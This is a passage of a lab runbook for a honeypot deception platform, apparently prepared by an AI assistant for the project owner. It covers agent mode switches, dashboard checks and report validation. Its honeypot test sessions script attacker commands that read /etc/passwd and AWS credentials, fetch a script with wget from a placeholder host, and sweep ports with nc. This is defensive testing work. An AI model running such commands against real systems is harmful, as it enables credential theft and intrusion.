     cd ~/projects/Main-Repo
     git status --short --untracked-files=no
     git switch --detach mc-agent-v2
     git log -1 --oneline
     ls -l data/app/db/
     sudo cp -p data/app/db/platform.sqlite3 data/app/db/platform.sqlite3.bak-$(date +%Y%m%d)-pre-v2
     sudo sha256sum data/app/db/platform.sqlite3 data/app/db/platform.sqlite3.bak-*-pre-v2
     ```
     `git status` must print nothing before the switch.
   - **b. Build, start (still v1 shadow), check health and the migration.**
     ```bash
     sudo -E deploy/build.sh
     sudo docker compose --profile application up -d
     sudo docker compose --profile application ps
     .venv/bin/python scripts/phase15v2/lab_checks.py health --evidence docs/phases/evidence/mc_v2_stage4_lab.json
     ls data/app/db/ | grep bak-schema3
     python3 -c "import sqlite3; c=sqlite3.connect('file:data/app/db/platform.sqlite3?mode=ro', uri=True); print(c.execute(\"SELECT value FROM meta WHERE key='schema_version'\").fetchone()[0])"
     ```
   - **c. Warm start** (as yourself, no sudo; your v1 table `data/app/state/adaptive/qtable.json` is not touched):
     ```bash
     .venv/bin/python scripts/adaptive_v2/warmstart.py --bundle artifacts/rl/cdp-adaptive-bundle-v2-20261126-5c786a8782b9 --out reports/adaptive_v2/warmstart
     mkdir -p data/app/state/adaptive/v2
     install -m 0600 reports/adaptive_v2/warmstart/qtable.json data/app/state/adaptive/v2/qtable.json
     install -m 0600 reports/adaptive_v2/warmstart/config.json data/app/state/adaptive/v2/config.json
     sha256sum data/app/state/adaptive/v2/qtable.json data/app/state/adaptive/v2/config.json
     ```
   - **d. v2 shadow, the start of the Stage 4 sessions, and the "before" counters.**
     ```bash
     sed -i '/^ORCHESTRATOR_MODE=/d;/^ADAPTIVE_AGENT=/d;/^ADAPTIVE_QTABLE=/d;/^ADAPTIVE_QTABLE_SHA256=/d;/^ADAPTIVE_CONFIG=/d;/^ADAPTIVE_POLICY=/d' .env
     printf 'ORCHESTRATOR_MODE=shadow\nADAPTIVE_AGENT=v2\nADAPTIVE_QTABLE=/app/state/adaptive/v2/qtable.json\nADAPTIVE_CONFIG=/app/state/adaptive/v2/config.json\n' >> .env
     sudo docker compose --profile application up -d ai-core
     .venv/bin/python scripts/adaptive_v2/stage4.py preflight --stage shadow --expect-mode shadow --expect-guard detect --expect-sha ec736076c59fee1470deb47674d095127ab6c3c1732d68490c45a2a781ff865e --signed-by <your name>
     date -u +%Y-%m-%dT%H:%M:%S.000000Z | tee reports/adaptive_v2/stage4-since.txt
     .venv/bin/python scripts/adaptive_v2/stage4.py egress stage4-before
     ```
     Run the Kali session, then:
     ```bash
     .venv/bin/python scripts/phase15v2/lab_checks.py shadow --last-session --evidence docs/phases/evidence/mc_v2_stage4_lab.json
     ```
   - **e. act-frozen with a v2 probe table** (it prefers PROFILE_D wherever it is permitted, D-285):
     ```bash
     sudo docker compose --profile application exec -T ai-core python3 -m ai_core.adaptive.cli_mc probe-table --prefer 5 --out /app/state/adaptive/v2-probe/qtable.json
     PROBE=$(sha256sum data/app/state/adaptive/v2-probe/qtable.json | cut -d' ' -f1); echo $PROBE
     sed -i '/^ORCHESTRATOR_MODE=/d;/^ADAPTIVE_AGENT=/d;/^ADAPTIVE_QTABLE=/d;/^ADAPTIVE_QTABLE_SHA256=/d;/^ADAPTIVE_CONFIG=/d;/^ADAPTIVE_POLICY=/d' .env
     printf 'ORCHESTRATOR_MODE=act-frozen\nADAPTIVE_AGENT=v2\nADAPTIVE_QTABLE=/app/state/adaptive/v2-probe/qtable.json\nADAPTIVE_QTABLE_SHA256=%s\nADAPTIVE_CONFIG=/app/state/adaptive/v2/config.json\n' "$PROBE" >> .env
     sudo docker compose --profile application up -d ai-core
     .venv/bin/python scripts/adaptive_v2/stage4.py preflight --stage act-frozen-probe --expect-mode act-frozen --expect-guard detect --expect-sha $PROBE --signed-by <your name>
     ```
     Run the Kali session, then:
     ```bash
     .venv/bin/python scripts/phase15v2/lab_checks.py act --last-session --evidence docs/phases/evidence/mc_v2_stage4_lab.json
     ```
   - **f. act-frozen on the pinned warm-start table** (only checks that the real table loads under its pin; no Kali
     session):
     ```bash
     sed -i '/^ORCHESTRATOR_MODE=/d;/^ADAPTIVE_AGENT=/d;/^ADAPTIVE_QTABLE=/d;/^ADAPTIVE_QTABLE_SHA256=/d;/^ADAPTIVE_CONFIG=/d;/^ADAPTIVE_POLICY=/d' .env
     printf 'ORCHESTRATOR_MODE=act-frozen\nADAPTIVE_AGENT=v2\nADAPTIVE_QTABLE=/app/state/adaptive/v2/qtable.json\nADAPTIVE_QTABLE_SHA256=ec736076c59fee1470deb47674d095127ab6c3c1732d68490c45a2a781ff865e\nADAPTIVE_CONFIG=/app/state/adaptive/v2/config.json\n' >> .env
     sudo docker compose --profile application up -d ai-core
     .venv/bin/python scripts/adaptive_v2/stage4.py preflight --stage act-frozen-candidate --expect-mode act-frozen --expect-guard detect --expect-sha ec736076c59fee1470deb47674d095127ab6c3c1732d68490c45a2a781ff865e --signed-by <your name>
     ```
   - **g. act-learn on a scratch copy of the warm start, then the resume check.**
     ```bash
     mkdir -p data/app/state/adaptive/v2-scratch
     install -m 0600 data/app/state/adaptive/v2/qtable.json data/app/state/adaptive/v2-scratch/qtable.json
     sed -i '/^ORCHESTRATOR_MODE=/d;/^ADAPTIVE_AGENT=/d;/^ADAPTIVE_QTABLE=/d;/^ADAPTIVE_QTABLE_SHA256=/d;/^ADAPTIVE_CONFIG=/d;/^ADAPTIVE_POLICY=/d' .env
     printf 'ORCHESTRATOR_MODE=act-learn\nADAPTIVE_AGENT=v2\nADAPTIVE_QTABLE=/app/state/adaptive/v2-scratch/qtable.json\nADAPTIVE_CONFIG=/app/state/adaptive/v2/config.json\n' >> .env
     sudo docker compose --profile application up -d ai-core
     .venv/bin/python scripts/adaptive_v2/stage4.py preflight --stage act-learn-scratch --expect-mode act-learn --expect-guard detect --signed-by <your name>
     ```
     Run the Kali session, then:
     ```bash
     .venv/bin/python scripts/phase15v2/lab_checks.py learn --last-session --evidence docs/phases/evidence/mc_v2_stage4_lab.json
     sudo docker compose --profile application restart ai-core
     .venv/bin/python scripts/phase15v2/lab_checks.py learn --resume-check --evidence docs/phases/evidence/mc_v2_stage4_lab.json
     ```
   - **h. Restart ai-core during an active session** (still act-learn on the scratch table). On Kali, log in and type
     `uname -a` and `cat /etc/passwd`, then **keep the session open**. On the VM:
     ```bash
     sudo docker compose --profile application restart ai-core
     ```
     Wait 15 seconds. Then on Kali type `ls -la /root`, `cat /root/.aws/credentials` and `exit`. On the VM:
     ```bash
     .venv/bin/python scripts/adaptive_v2/stage4.py recovery --last-session
     ```
   - **i. Controller down, then recovery** (as OT-11 e):
     ```bash
     sudo docker compose --profile application stop controller
     ```
     Wait 10 seconds, run the Kali session, then:
     ```bash
     .venv/bin/python scripts/phase15v2/lab_checks.py controller-down --last-session --evidence docs/phases/evidence/mc_v2_stage4_lab.json
     sudo docker compose --profile application start controller
     ```
     Wait 10 seconds, run the Kali session once more, then:
     ```bash
     .venv/bin/python scripts/phase15v2/lab_checks.py learn --last-session --evidence docs/phases/evidence/mc_v2_stage4_lab.json
     ```
   - **j. Network boundary (L15-7), on Kali:**
     ```bash
     for p in 22 2222 2223 2224 8000 8501 9000 9100; do nc -zv -w 2 10.77.10.10 $p; done
     ```
   - **k. Scripted burst (L15-8)** on the probe table again. On the VM:
     ```bash
     PROBE=$(sha256sum data/app/state/adaptive/v2-probe/qtable.json | cut -d' ' -f1)
     sed -i '/^ORCHESTRATOR_MODE=/d;/^ADAPTIVE_AGENT=/d;/^ADAPTIVE_QTABLE=/d;/^ADAPTIVE_QTABLE_SHA256=/d;/^ADAPTIVE_CONFIG=/d;/^ADAPTIVE_POLICY=/d' .env
     printf 'ORCHESTRATOR_MODE=act-frozen\nADAPTIVE_AGENT=v2\nADAPTIVE_QTABLE=/app/state/adaptive/v2-probe/qtable.json\nADAPTIVE_QTABLE_SHA256=%s\nADAPTIVE_CONFIG=/app/state/adaptive/v2/config.json\n' "$PROBE" >> .env
     sudo docker compose --profile application up -d ai-core
     ```
     On Kali:
     ```bash
     printf 'uname -a\ncat /etc/passwd\nls -la /root\ncat /root/.aws/credentials\nwget http://example.invalid/x.sh\nexit\n' | ssh -tt -p 2222 <user>@10.77.10.10
     ```
     On the VM:
     ```bash
     .venv/bin/python scripts/phase15v2/lab_checks.py burst --last-session --evidence docs/phases/evidence/mc_v2_stage4_lab.json
     ```
   - **l. Safety checks over every Stage 4 session (AC13C-6).**
     ```bash
     .venv/bin/python scripts/adaptive_v2/stage4.py egress stage4-after
     ls reports/adaptive_v2/egress/
     .venv/bin/python scripts/adaptive_v2/stage4.py safety --since "$(cat reports/adaptive_v2/stage4-since.txt)" --egress-before reports/adaptive_v2/egress/<the …-stage4-before.txt file> --egress-after reports/adaptive_v2/egress/<the …-stage4-after.txt file>
     ```
   - **m. Finish in v2 shadow on the warm-start table** (decides, never submits or learns; nothing is written to the
     table). Delete the probe and scratch tables:
     ```bash
     sed -i '/^ORCHESTRATOR_MODE=/d;/^ADAPTIVE_AGENT=/d;/^ADAPTIVE_QTABLE=/d;/^ADAPTIVE_QTABLE_SHA256=/d;/^ADAPTIVE_CONFIG=/d;/^ADAPTIVE_POLICY=/d' .env
     printf 'ORCHESTRATOR_MODE=shadow\nADAPTIVE_AGENT=v2\nADAPTIVE_QTABLE=/app/state/adaptive/v2/qtable.json\nADAPTIVE_CONFIG=/app/state/adaptive/v2/config.json\n' >> .env
     sudo docker compose --profile application up -d ai-core
     rm -rf data/app/state/adaptive/v2-probe data/app/state/adaptive/v2-scratch
     ls data/app/state/adaptive data/app/state/adaptive/v2
     sha256sum data/app/state/adaptive/v2/qtable.json data/app/state/adaptive/qtable.json
     for s in cowrie ai-core controller safety-guard; do echo "$s $(sudo docker inspect --format '{{.Image}}' $(sudo docker compose --profile application ps -q $s))"; done
     ```
5. **Expected:**
   - **a:** `git log` shows the commit Claude named. The two `sha256sum` hashes are identical.
   - **b:**
     - the build log shows `PASSED (successes=53)`;
     - `ps` shows the five services `running` (Cowrie `healthy`);
     - `health` ends `PASS`;
     - `ls` shows one `platform.sqlite3.bak-schema3-<UTC>` file;
     - the last command prints `4`.
   - **c:** the script prints `qtable_sha256` `ec736076c59f…` and `live_config_sha256` `3dd28f4978b5…`. `sha256sum`
     prints `ec736076c59fee1470deb47674d095127ab6c3c1732d68490c45a2a781ff865e` for `qtable.json` and
     `b701eb5abe3a6efa3cf300376805bbf73c9146e0ce3a6f5359d6f0f9040968c8` for `config.json`.
   - **d to g, every `preflight`:** six lines `1_guard_mode: ok` … `6_agent: ok`, then `PASS`. The agent reports
     `cdp-adaptive-agent-v2` in the expected mode, with the expected table where one is given.
   - **d (shadow):** `PASS`; decisions recorded, nothing submitted, nothing learned, the table unchanged.
   - **e (act-frozen, probe):** `PASS`. The opening decision selected action 5 (PROFILE_D), was applied with a
     matching read-back, and deception events of PROFILE_D follow. On Kali, `ls -la /root` shows `.aws` and
     `cat /root/.aws/credentials` prints a synthetic file marked `cdpdecoy`.
   - **f:** the `preflight` passes. `6_agent` shows `qtable_loaded_sha256` `ec736076c59f…`.
   - **g:**
     - `learn` ends `PASS`: with agent v2 the transitions appear when the session ends, with all seven reward components
       and a terminal one, and the table changed since the start checkpoint;
     - `--resume-check` ends `PASS`: the restart loaded exactly the table saved at shutdown.
   - **h:** `recovery` ends `PASS`:
     - the session's episode is `applied`, with exactly one `COMMITTED` journal row, once in the table's
       `applied_episodes`;
     - its steps are complete and contiguous;
     - no snapshot is left;
     - a start checkpoint lies between its first and last decision.

     That is the restart restoring the session exactly, not discarding it.
   - **i:** `controller-down` ends `PASS` (nothing applied, fail closed). The second `learn` ends `PASS`.
   - **j:** only port 2222 reports `succeeded`/`open`.
   - **k:** `burst` ends `PASS`. It is a measurement: if the session finished before PROFILE_D applied, that is the
     known burst limitation, not a failure.
   - **l:** `safety` prints the six checks, each `ok`, then `PASS`:
     - zero outbound packets between the captures and no transfer event;
     - no profile applied to a closed or contained session;
     - only permitted actions;
     - every checkpoint written since the start loads and matches its hash (v2 format);
     - no ingestion stall;
     - no guard trigger.
   - **m:** `ls` shows `qtable.json` (your v1 table), `v2/` and no `v2-probe` or `v2-scratch`. `v2/qtable.json` still
     hashes to `ec736076c59f…`, because Stage 4 never trains it.
6. **Verify:**
   ```bash
   python3 -c "import json; d=json.load(open('docs/phases/evidence/mc_v2_stage4_lab.json')); [print(k, v['pass'], v['reasons']) for k, v in sorted(d['checks'].items())]"
   ls docs/phases/evidence/mc_v2_stage4/
   ```
   - The first command lists L15-1, L15-2, L15-3, L15-4, L15-4-resume, L15-5, L15-6, L15-8 and L15-8-burst, each `True`.
   - The folder holds the four `preflight` records, the `recovery` record and the `safety` record.
7. **Send back:**
   - the `git log -1 --oneline` line, the build log's `PASSED`/`FAILED` line, the `ps` output, the migration line
     (`4`) and the backup file name;
   - the two `sha256sum` lines of step c and of step m;
   - the last line of every helper run, and the whole output of any run that ends in `FAIL`;
   - the Kali transcripts (d, e, g, h, i twice, k) and the `nc` output;
   - the image IDs printed at the end of step m;
   - the verify output.

   The evidence files are in the repository working tree, so Claude reads them directly once you say it is done.

   **Going back to v1 at any point:** remove the six agent keys, put back `ORCHESTRATOR_MODE=shadow` and recreate
   ai-core. The v1 code ignores the v2 tables, and your v1 table was never changed. Returning the checkout to your
   branch (`git switch phase15-v2-live-loop`) and rebuilding restores the v1 image.

## OT-21 — Phase 16: build and start the Flask dashboard, open it from the management side

*(The Streamlit download approval of the earlier Phase 16 plan is void: the owner replaced Streamlit with Flask, D-356. Nothing needs approving here.)*

1. **Why:** the dashboard image has never run in the lab, and it is now a Flask image (D-356). Until it runs, Phase 16's live acceptance criteria AC16-2 to AC16-6 cannot be checked and the verdict stays BLOCKED.
2. **What:** build only the dashboard image, start only the dashboard service, check that it listens on the management address only, and look at all ten pages in both themes. This **replaces the dashboard container that runs on `10.77.20.10:8501` today** (the older image); `ai-core` and every other service stay as they are.
3. **Where:** the Ubuntu VM, repository root `~/projects/Main-Repo`, and a browser on the management side (the analyst VM `10.77.20.20`, or a browser on the VM console).
   - **Prerequisites:** OT-03 (`.env` has `AI_CORE_API_TOKEN` and `DASHBOARD_BIND_IP=10.77.20.10`) and the stack from OT-11 running (`ai-core` up).
   - **Commit:** Claude names the Phase 16 commit in chat. Until you merge it (Claude never merges), run everything from its worktree `W` below. The worktree has no `.env` of its own, so `DC` points compose at the one in `~/projects/Main-Repo`; the compose project name is fixed (`autonomous-deception`), so the new dashboard container replaces the old one in the same network.
4. **Commands:**
   - **a. Set up the shell and check the commit:**
     ```bash
     W=~/projects/Main-Repo/.claude/worktrees/phase16-dashboard-c267df
     cd $W
     DC="sudo docker compose --env-file $HOME/projects/Main-Repo/.env --profile application"
     git log -1 --oneline
     git status --short --untracked-files=no
     ```
   - **b. Build and start only the dashboard** (no other service is rebuilt or restarted; do not use `deploy/build.sh`, it rebuilds everything):
     ```bash
     $DC build dashboard
     $DC up -d --no-deps dashboard
     $DC ps dashboard
     ```
   - **c. Check the bind and the health check:**
     ```bash
     ss -ltn | grep ':8501'
     curl -s http://10.77.20.10:8501/healthz
     ```
   - **d. Look at it.** Open `http://10.77.20.10:8501` in the browser on the management side. Then:
     - click each of the ten pages in the left menu (Platform Health, Live Sessions, Session Detail, ML Intent Results, RL Decisions, RL Agent, Deception Effects, Containment, Reports, Experiment Metrics);
     - press **Light**, **Dark** and **System** under Appearance, reload the page each time: the choice must stay;
     - watch **Updated hh:mm:ss UTC** at the top right of a page: it must change every 2 to 5 seconds without you doing anything.
5. **Expected:**
   - `git log` shows the commit Claude named; `git status` prints nothing.
   - `build` ends with `Image ... Built`; `ps` shows the `dashboard` service `Up` and, after about 10 to 40 seconds, `(healthy)`.
   - `ss` shows `10.77.20.10:8501` and **no** `0.0.0.0:8501` or `*:8501`; `curl` prints `{"status":"ok"}`.
   - Every page opens. The label **[LAB]** is next to each title (never [SIM]). If AI Core is down, a page shows a boxed failure notice that starts with `AI Core API:`; that is the dashboard working, not a dashboard fault.
6. **Verify:**
   ```bash
   $DC ps dashboard
   $DC logs --tail 5 dashboard
   ```
   `ps` says `healthy`; the log shows `Serving on http://0.0.0.0:8501` (that is inside the container; the published port is bound to `10.77.20.10` only).
7. **Send back:** the `git log -1 --oneline` line, the `ps` line, the `ss` line, the `curl` output, and one line saying yes or no to each of the three checks in step d (pages open, theme stays after reload, time changes by itself). Do not send screenshots yet (OT-25).

---

## OT-22 — Phase 16: compare the dashboard with the database for one live Kali session

1. **Why:** AC16-2 asks that the sessions and classifier results the dashboard shows match the database for at least one live Kali session. The helper compares what the dashboard container reads and formats with the database rows, read-only.
2. **What:** run one short Kali session, find its ID, export what the dashboard shows for it, and compare that with the database.
3. **Where:** Kali (`10.77.10.20`) for the session; the Ubuntu VM, repository root, for the rest.
   - **Prerequisite:** OT-21 done. The helper is `dashboard/tools/compare_session.py` (it is inside the dashboard image, and in the repository). Use the same shell as OT-21 (`W`, `DC`); in a new terminal run its step a first.
4. **Commands:**
   - **a. Kali session** (type the lines yourself; never paste credentials into the chat). Use a test credential from `data/cowrie/etc/userdb.txt`:
     ```bash
     ssh -p 2222 <user>@10.77.10.10
     ```
     Then type, a few seconds apart, and finish with `exit`:
     ```
     uname -a
     cat /etc/passwd
     ls -la /root
     cat /root/.aws/credentials
     exit
     ```
   - **b. Find the session ID.** Wait about 20 seconds. In the dashboard open **Live Sessions**; the newest row with source `10.77.10.20` is yours. Click its ID: the address bar then ends with `?session=` and 12 characters. Put them into a variable (copy only those 12 characters):
     ```bash
     ID=<the 12 characters>
     ```
   - **c. Export what the dashboard shows** (runs inside the dashboard container; the token never leaves it):
     ```bash
     $DC exec -T dashboard python /app/dashboard/tools/compare_session.py export --session "$ID" < /dev/null > /tmp/p16-export.json
     wc -c /tmp/p16-export.json
     ```
   - **d. Compare with the database** (read-only):
     ```bash
     python3 dashboard/tools/compare_session.py check --session "$ID" --export /tmp/p16-export.json --db ~/projects/Main-Repo/data/app/db/platform.sqlite3
     ```
5. **Expected:**
   - `wc` prints a few hundred bytes, not 0.
   - `check` prints eight lines that start with `PASS` (source address, store status, command count, commands shown, classifier results, decisions, and two for the sessions-table row) and then `RESULT: PASS`.
   - If the session had no decision yet (for example `ORCHESTRATOR_MODE=off`), the decisions line still passes with two empty lists.
6. **Verify:** the exit status of the last command: `echo $?` prints `0`. Any `FAIL` line names what differs (dashboard value against database value); it prints counts and identifiers, never command text.
7. **Send back:** the whole output of step d and the output of `echo $?`. On a FAIL, also say whether the session was still open when you ran step c.

---

## OT-23 — Phase 16: download a STIX and a PDF report through the dashboard

1. **Why:** AC16-4 asks that both report formats download through the API only. The dashboard streams the files from AI Core; it makes no report itself.
2. **What:** download both files of one report in the browser and check them against the hashes the Reports page shows.
3. **Where:** the browser on the management side for the downloads; the Ubuntu VM terminal (or wherever the files landed) for the checks.
   - **Prerequisite:** OT-21 done, and at least one report listed on the **Reports** page. Reports are created by AI Core when a session is finalized, if `REPORTS_ENABLED` is not `0` (the default is on). If the list is empty, finish one Kali session as in OT-22 and wait a minute.
4. **Commands:**
   - **a. Download:** open **Reports**, pick a report in the selector, and click **Download STIX 2.1 bundle** and **Download PDF report**. Note the report ID shown under the selector.
   - **b. Check the files** (replace the folder if your browser saves elsewhere):
     ```bash
     cd ~/Downloads
     file <REPORT_ID>.pdf
     python3 -m json.tool <REPORT_ID>.stix.json | head -3
     python3 -m json.tool <REPORT_ID>.stix.json | grep -m1 '"type": "bundle"'
     sha256sum <REPORT_ID>.pdf <REPORT_ID>.stix.json
     ```
5. **Expected:**
   - `file` says `PDF document`. `json.tool` prints a JSON object whose first keys are `"id": "bundle--…"` and `"objects": [` (the file keeps its keys in alphabetical order, so the top-level `"type": "bundle"` comes last; the `grep` finds it). *Correction after OT-23 run 1: the first version of this guide said the output starts with `"type": "bundle"`; it does not.*
   - The two `sha256sum` values equal the **PDF SHA-256** and **STIX SHA-256** rows on the Reports page.
6. **Verify:** compare the hashes by eye, first 16 characters are enough, then say yes or no.
7. **Send back:** the `file` line, the `json.tool` and `grep` output, the two hash lines, and yes or no for the hash match. Do not send the report files.

---

## OT-24 — Phase 16: confirm from Kali that port 8501 is unreachable

1. **Why:** AC16-6 and T15: the dashboard must be reachable only from the management network. This is the check from the attacker side.
2. **What:** from Kali, try the dashboard's port on both VM addresses and on the dashboard's own management address.
3. **Where:** Kali (`10.77.10.20`) terminal. The VM's honeypot-facing address is `10.77.10.10`, its management address `10.77.20.10`.
   - **Prerequisite:** OT-21 done and the dashboard `healthy`.
4. **Commands:** on Kali:
   ```bash
   curl -sS --max-time 5 http://10.77.10.10:8501/healthz; echo "exit $?"
   curl -sS --max-time 5 http://10.77.20.10:8501/healthz; echo "exit $?"
   nc -zv -w 5 10.77.10.10 8501; echo "exit $?"
   ```
5. **Expected:** every command fails: `curl` prints `Connection refused` or `timed out` and `exit` is not `0` (7 or 28); `nc` prints a failure and a non-zero exit. No `{"status":"ok"}` appears.
6. **Verify:** on the VM, the published port is still only on the management address: `ss -ltn | grep ':8501'` prints `10.77.20.10:8501` only.
7. **Send back:** the six lines from Kali (three commands, three exit lines) and the `ss` line from the VM. If any command printed `{"status":"ok"}`, stop the dashboard with `$DC stop dashboard` (the `DC` variable of OT-21) and send the output.

---

## OT-25 — Phase 16: capture screenshots in Light and Dark mode

1. **Why:** Phase 20 needs screenshots of the finished dashboard, labelled with their evidence type. The live dashboard shows **[LAB]**, so these are [LAB] screenshots.
2. **What:** take one screenshot of each of these views in **Light** and again in **Dark**: Platform Health, Live Sessions, Session Detail (the session of OT-22), RL Decisions, RL Agent, Deception Effects, Containment, Reports. Name them `<page>-<light|dark>.png`.
3. **Where:** a browser on the management side, window at least 1280 pixels wide, at `http://10.77.20.10:8501`.
   - **Prerequisite:** OT-21 and OT-22 done, so there is a session with decisions to show.
4. **Commands:** none. For each page: choose the theme under **Appearance** (left menu, bottom), wait for the **Updated** time to change once, and take a full-window screenshot. Keep the **[LAB]** label next to the title in every picture.
5. **Expected:** both themes look complete (not an inversion of each other); the burgundy accent appears only on the one large number, the selected menu item, the pressed theme button and the **Download PDF report** button; every table is readable without scrolling sideways at 1280 pixels or more, or scrolls inside its own box.
6. **Verify:** open two of the files and check that **[LAB]** is visible and that no session ID in the pictures is one you would not want in the thesis.
7. **Send back:** tell Claude where the 16 files are (a folder under `reports/`, which is git-ignored, is fine). Claude lists them in the Phase 16 report; the files are not committed.

---

## OT-26 — Phase 16: rebuild the dashboard with the live-data fixes and check three lines

1. **Why:** looking at the deployed pages with real data, Claude found three display defects that the mock data could not show (D-362): the controller policy was printed as a raw dictionary, four counts were capped by their request limits without saying so, and one label read "None". They are fixed in the commit after `fade76e`; the container you started in OT-21 still runs the older image.
2. **What:** rebuild and restart only the dashboard, then run three `curl` lines and read the health state.
3. **Where:** the Ubuntu VM, the same shell as OT-21 (if it is a new terminal, run OT-21 step a first). **Prerequisite:** Claude has told you the fix commit; `git log -1 --oneline` must show it.
4. **Commands:**
   ```bash
   cd $W
   git log -1 --oneline
   $DC build dashboard
   $DC up -d --no-deps dashboard
   ```
   Wait 40 seconds, then:
   ```bash
   $DC ps dashboard
   curl -s http://10.77.20.10:8501/rl-agent/live | grep -o 'cdp-permitted-actions-v1, valid, sha256 [0-9a-f]*\.\.\.'
   curl -s http://10.77.20.10:8501/live-sessions/live | grep -o 'Counts and rows cover the newest 200 sessions of [0-9,]*'
   curl -s http://10.77.20.10:8501/rl-agent/live | grep -c "{&#39;"
   ```
5. **Expected:** `ps` ends with `(healthy)`. The first `curl` prints one line (the policy version, `valid`, and the first 12 characters of its SHA-256). The second prints one line with the number of sessions in the database. The third prints `0`.
6. **Verify:** open **RL Agent** and **Live Sessions** in the browser: the policy reads as one short line, and a boxed notice names the cap under the big number on Live Sessions (and on Reports, ML Intent Results and Deception Effects when their lists are that long).
7. **Send back:** the `git log` line, the `ps` line (it should say healthy; this also closes the health state that OT-21 left unreported) and the three `curl` outputs.

---

## OT-27 — Phase 17: approve the official STIX validator download and validate sample bundles

**Run 1 (2026-12-04):** step c passed (`stix2-validator` 3.3.2 and 28 dependencies installed; `cpe` was built locally from its source distribution). Step 2 was skipped, so step 4 found no bundle: `0 bundles, 0 failing`, `exit 0`, and `grep -c` printed `0`. That was a defect in the helper (an empty directory counted as a pass), now fixed: it exits 1 and says "nothing was validated". Claude then ran the validator on its own copy of the samples: it rejected one bundle (`x_cdp_containment: null`, D-373), which is fixed. **Run 2 (2026-12-04, the owner, commit `3315395`): done.** Steps 2 and 4 printed three lines ending `project: pass  official: pass`, `3 bundles, 0 failing`, `exit 0`, and the `grep` printed `3`. Run 1's redo text follows for the record. **Redo (done):** in the Phase 17 worktree run `git log -1 --oneline` (it must show the commit Claude names), then step 2 and step 4 below; the validator is already installed, so skip step 3. Expected: three lines ending `project: pass  official: pass`, `3 bundles, 0 failing`, `exit 0`, and `3` from the `grep`.

1. **Why:** AC17-2 asks that a bundle passes the official OASIS STIX 2.1 validator, not only the project's own check. Claude cannot download it without your approval, and the validator is a Python package that would also change the pip freeze if it went into the repository's environments, so it goes into a scratch virtual environment outside the repository.
2. **What:** build sample reports from the synthetic test sessions (every datum in them is labelled `[SIM]`, none is lab data), install `stix2-validator` and its dependencies from PyPI into `~/.cache/cdp-stix-venv`, run the validator over the three sample bundles, and delete the scratch environment if you like. The download is your decision: the first command of step c is the only network use of this task.
3. **Where:** the Ubuntu VM. The scripts are on branch `phase17-reports`, which is checked out in the worktree below (the main checkout is not changed by this task). The repository's `.venv` lives in the main checkout and is used only to run the sample generator.
4. **Commands:**
   - **a. Check the commit** Claude named:
     ```bash
     W17=~/projects/Main-Repo/.claude/worktrees/phase17-reports
     cd $W17
     git log -1 --oneline
     git status --short --untracked-files=no
     ```
   - **b. Write the samples** (three sessions: one normal, two contained; the files are byte-identical on every run):
     ```bash
     ~/projects/Main-Repo/.venv/bin/python scripts/phase17/make_samples.py --out ~/cdp-phase17-samples
     ls -l ~/cdp-phase17-samples
     ```
   - **c. Install the validator (the download you approve).** `pip` prints each file's name and size as it goes:
     ```bash
     python3 -m venv ~/.cache/cdp-stix-venv
     ~/.cache/cdp-stix-venv/bin/pip install stix2-validator
     ```
   - **d. Validate:**
     ```bash
     ~/.cache/cdp-stix-venv/bin/python scripts/phase17/validate_stix.py --dir ~/cdp-phase17-samples --out ~/cdp-phase17-validation.json --require-official
     echo "exit $?"
     ```
   - **e. Optional clean-up** (nothing else uses the scratch environment):
     ```bash
     rm -rf ~/.cache/cdp-stix-venv
     ```
5. **Expected:**
   - `git status` prints nothing; `git log` shows the commit Claude named.
   - `make_samples.py` prints three lines (`sample-normal`, `sample-contained-block-failed`, `sample-contained-verified`); `ls` shows six files (three `.pdf`, three `.stix.json`).
   - `pip` ends with `Successfully installed ...`.
   - `validate_stix.py` prints three lines ending `project: pass  official: pass`, then `3 bundles, 0 failing`, and `exit 0`. The official validator may print warnings (recommended practices); only an error makes a bundle fail.
6. **Verify:** `exit 0`, and `grep -c '"official": "pass"' ~/cdp-phase17-validation.json` prints `3`.
7. **Send back:** the `pip` lines that name the downloaded files and their sizes, the output of step d, and `~/cdp-phase17-validation.json`. If a bundle fails, send the whole output as it is; Claude fixes the generator (the official validator's message names the object and the rule). Later, after OT-29, the same command can be pointed at `~/projects/Main-Repo/reports/generated` for the live bundles.

---

## OT-28 — Phase 17: back up the database, check out `phase17-reports`, rebuild and start ai-core

**Run 1 (2026-12-04, the owner): done.** Every step matched, with three differences from this guide: (1) `ps` showed `Up` without `(healthy)`, because ai-core has no health check, so `Up` is the expected state; (2) the `ls | grep bak` listing also shows `-shm` and `-wal` files next to the backups, which SQLite creates when a copy is opened (zero or 32 KB, harmless; the two beside `...bak-schema1-...` came from Claude's read-only test of the backup command on that old copy, and they may be deleted); (3) the status line printed `[('ready', 3378)]`, so the one missing report was written at start. The log showed the expected `ADAPTIVE_CONFIG_unusable ... running as shadow` line and `ai-core service started mode=shadow requested=shadow policy=agent reports=True`; the classifier runs on the rule fallback, as in the default image.

1. **Why:** the running ai-core still writes the old reports (Helvetica text, no lifecycle). The new report code, the embedded fonts, the idle-tick sweep and the four new `reports` columns (D-369) only run after ai-core is rebuilt from `phase17-reports`.
2. **What:** stop ai-core, copy the database, check out the branch in the main checkout (compose bind-mounts `data/` and `reports/` relative to it), rebuild only ai-core, start it, and check the migration.
3. **Where:** the Ubuntu VM, repository root `~/projects/Main-Repo` (not the worktree: the worktree has no `data/` and a compose run from it would create empty ones).
   - **State checked on 2026-12-04 (read-only):** the main checkout is detached on `c96693b` (`mc-agent-v2`, tracked files clean, 92 untracked files, none of which the switch touches). `.env` has `ORCHESTRATOR_MODE=shadow`, `ADAPTIVE_AGENT=v2`, `ADAPTIVE_QTABLE=/app/state/adaptive/v2/qtable.json` and `ADAPTIVE_CONFIG=/app/state/adaptive/v2/config.json`. The database is already at schema 4 (the agent-v2 migration), with 3378 sessions, all closed, and 3377 reports.
   - **Decide first.** Rebuilding ai-core from `phase17-reports` replaces the agent-v2 build (OT-20) with the Phase 15 v2 agent:
     - **The agent-v2 lines in `.env` are read, not ignored.** The Phase 17 build reads `ADAPTIVE_CONFIG`, finds a `cdp-adaptive-config-v2` file where it wants v1, and runs as **shadow on its default settings, with no table, writing nothing** (it logs `adaptive_agent ADAPTIVE_CONFIG_unusable: ...; running as shadow`). That is safe and enough for the report checks (shadow records decisions, and the report shows them), so this guide leaves `.env` alone: going back needs no `.env` change. `ADAPTIVE_AGENT` is not read. If you want the live report to carry a Q-table hash too, say so and Claude gives the two `.env` lines for the v1 table; that is optional.
